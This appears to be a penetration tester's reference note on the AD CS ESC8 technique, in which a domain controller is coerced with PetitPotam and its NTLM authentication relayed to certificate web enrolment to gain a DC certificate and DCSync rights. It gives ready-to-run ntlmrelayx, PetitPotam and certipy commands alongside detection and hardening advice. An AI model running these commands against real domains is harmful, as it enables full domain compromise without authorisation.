---
note_id: AD-4C-13
title: "ADCS ESC8 (NTLM relay to CA web enrollment)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [impacket, petitpotam, coercer, certipy]
canvas_node_id: dbd774894f05
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# ADCS ESC8 (NTLM relay to CA web enrollment)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `impacket`, `petitpotam`, `coercer`, `certipy`
> **Detection:** Certificate issuance outside normal workflow; relay traffic to /certsrv/.

---

### Affected object / attribute
**ADCS web-enrolment endpoint** (`/certsrv/`) — NTLM authentication.

### Concept (deep)
HTTP enrolment accepts **NTLM**. Coerce a DC/privileged machine and **relay** to the endpoint → **machine certificate** → **PKINIT** → DCSync rights.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant V as DC (coerced)
    participant A as ntlmrelayx
    participant CA as /certsrv
    V->>A: NTLM
    A->>CA: Relay NTLM
    CA-->>A: DC machine certificate
    A->>A: PKINIT → TGT (DC$)
    A->>A: DCSync
```

### Commands
```bash
# ── Relay to ADCS ────────────────────────────────────────────────────
ntlmrelayx.py -t http://10.10.10.20/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController

# ── Coerce a DC ──────────────────────────────────────────────────────
python3 PetitPotam.py 10.10.10.99 10.10.10.5

# ── Authenticate with the issued certificate ────────────────────────
certipy auth -pfx dc.pfx -dc-ip 10.10.10.5
```

### Detection
NTLM auth to `/certsrv` (IIS **4624 type 3**); **EPA** + disable NTLM on the enrolment site; **4886** for `DomainController` template issued to a non-DC.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Upstream / Prerequisites:** [[AD CS ESC2 (broad certificate purpose)]] *(broad purpose / relay)*
- **Downstream / Next Steps:** [[AD CS ESC10 (weak certificate mapping)]] *(weak cert mapping)*
- **Related Concepts:** [[AD CS ESC11 (RPC enrollment relay exposure)]], [[Coerced authentication to NTLM relay]], [[Kerberos CNAME-abuse relay to ADCS (ESC8)]], [[Certighost]]
- **Tools Used:** [[impacket]], [[PetitPotam]], [[Coercer]], [[Certipy]]
- **Visual Map:** [[AD.canvas]]
